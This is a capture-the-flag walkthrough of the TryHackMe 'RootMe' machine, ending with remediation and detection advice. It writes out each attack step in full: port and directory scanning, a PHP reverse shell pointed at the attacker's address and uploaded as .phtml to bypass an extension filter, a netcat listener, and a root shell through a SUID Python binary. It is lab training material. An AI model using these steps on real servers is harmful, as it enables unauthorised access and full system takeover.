# RootMe

| | |
| --- | --- |
| **Platform** | TryHackMe |
| **Link** | <https://tryhackme.com/room/rrootme> |
| **Category** | Machine |
| **Difficulty** | Easy |
| **Target OS** | Linux (Ubuntu) |
| **Completed** | 2027-01-01 |

Short version: [summary.md](summary.md)

## Overview

RootMe is a Linux web server with a hidden page for uploading files. The page blocked `.php` files but not other endings that run as PHP, so I uploaded a reverse shell and got in as the web server's user.

Python had been given the SUID permission, which let me open a shell as root.

## Reconnaissance

I scanned every port first, then identified the services on the open ones.

```bash
export TARGET=TARGET_IP
nmap -p- --min-rate 1000 -oN ports.txt "$TARGET"
nmap -sV -sC -p 22,80 -oN services.txt "$TARGET"
```

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-title: HackIT - Home
```

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 22 | SSH | OpenSSH 8.2p1 | Needs credentials, which the website might provide |
| 80 | HTTP | Apache 2.4.41 | Best starting point. The `PHPSESSID` cookie shows that the site uses PHP |

## Enumeration

### HTTP on port 80

The home page had nothing to interact with, and there was no `robots.txt` or `sitemap.xml`. I searched for folders that weren't linked:

```bash
gobuster dir -u http://TARGET_IP -w /usr/share/wordlists/dirb/common.txt -o dirs.txt
```

```text
css                  (Status: 301) [Size: 314] [--> http://TARGET_IP/css/]
index.php            (Status: 200) [Size: 616]
js                   (Status: 301) [Size: 313] [--> http://TARGET_IP/js/]
panel                (Status: 301) [Size: 316] [--> http://TARGET_IP/panel/]
uploads              (Status: 301) [Size: 318] [--> http://TARGET_IP/uploads/]
```

Two of these stood out:

- **`/panel`** had a form for uploading files.
- **`/uploads`** had directory listing turned on. It was empty, but I could open it, so I expected my own uploads to appear there.

Together, they meant I might be able to put a file on the server and then run it. `index.php` confirmed that the site runs PHP, so that was the language to use.

## Initial access

**Weakness:** unrestricted file upload (CWE-434), because the filter only blocked some file endings (CWE-184)

I copied the PHP reverse shell that comes with Kali, then added my own VPN address and port. A reverse shell makes the target connect back to me.

```bash
cp /usr/share/webshells/php/php-reverse-shell.php shell.php
sed -i "s/127.0.0.1/YOUR_IP/; s/= 1234/= 4444/" shell.php
```

Uploading `shell.php` failed with `PHP não é permitido!`, which is Portuguese for "PHP is not allowed!". The simplest way to make that check is to look at the file's ending, so I tried another one that Apache can also run as PHP:

```bash
cp shell.php shell.phtml
```

This time the site replied `O arquivo foi upado com sucesso!`, meaning that the upload had worked. I started a listener, then opened `shell.phtml` from `/uploads`:

```bash
nc -lvnp 4444
```

```text
connect to [YOUR_IP] from (UNKNOWN) [TARGET_IP] 38418
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
```

I was in as `www-data`, the low-level account that Apache uses to run the website. I then made the shell easier to use:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
```

Searching the whole machine found the user flag in the web server's own folder:

```bash
find / -name "user.txt" 2>/dev/null
```

```text
/var/www/user.txt
```

## Privilege escalation

**From:** `www-data` **To:** `root`

**Weakness:** Python given the SUID permission (CWE-250)

I first checked whether `www-data` could run anything with `sudo`, but it needed a password I didn't have. I then looked for SUID files. These run with their owner's permissions, whoever starts them:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Most of the results were normal system tools, such as `passwd`, `mount` and `sudo`. One wasn't:

```text
/usr/bin/python2.7
```

Python runs whatever code it's given. With SUID set and root as the owner, that code runs with root's power. I used the SUID entry for Python on GTFOBins to open a shell:

```bash
/usr/bin/python2.7 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

The `-p` option stops the shell from dropping root's permissions when it starts. The prompt changed to `#`, and `id` showed `euid=0(root)`, so I could read the root flag:

```bash
cat /root/root.txt
```

## Flags

| Flag | Where it was found | Value |
| --- | --- | --- |
| User | `/var/www/user.txt` | `[REDACTED]` |
| Root | `/root/root.txt` | `[REDACTED]` |

## Dead ends

- **Uploading `shell.php`.** The site refused it. The error message told me that there was a filter, which led me to try a different ending.
- **Checking `sudo`.** `sudo -n -l` returned `a password is required`. `www-data` is a service account, and I had no password for it.
- **Missing Python in the SUID list.** I first picked out `sudo`, but it's meant to have SUID and it checks who you are. I needed a hint to spot that Python was the one that didn't belong.

## Fixing and detecting it

| Weakness | Fix | Detection |
| --- | --- | --- |
| Upload filter that only blocks some endings | Only allow the file types you need, check the contents as well as the name, and give each file a new random name | Uploads with endings such as `.phtml`, `.phar` or `.php5` |
| Uploaded files can be run as code | Store uploads outside the website's folder, or turn off PHP for the uploads folder | Requests for script files in `/uploads` in the Apache access log |
| Upload page open to anyone | Require a login for the upload page | Requests to `/panel` from unexpected addresses |
| Web server able to connect out to any address | Block outgoing connections that the server doesn't need | `www-data` starting a shell, or the web server opening unusual outgoing connections |
| SUID set on Python | Remove the SUID permission with `chmod u-s /usr/bin/python2.7` (Python itself can stay), and check regularly for unexpected SUID files | Alerts for new or changed SUID files, and for `python` running with root's permissions |

## Lessons learned

- **Blocking a file ending isn't the same as blocking a file type.** A list of what's allowed is safer than a list of what isn't.
- **An upload needs two things to become a shell.** The site has to accept the file, and the server has to run it.
- **Read error messages closely.** "PHP is not allowed" told me exactly what the filter was checking for.
- **For each SUID file, ask whether it needs root to do its job.** `passwd` does, but Python doesn't.

## Tools and references

- nmap, gobuster, netcat, and the PHP reverse shell included with Kali
- [GTFOBins: Python](https://gtfobins.github.io/gtfobins/python/)
- [CWE-434: Unrestricted Upload of File with Dangerous Type](https://cwe.mitre.org/data/definitions/434.html)
- [CWE-250: Execution with Unnecessary Privileges](https://cwe.mitre.org/data/definitions/250.html)
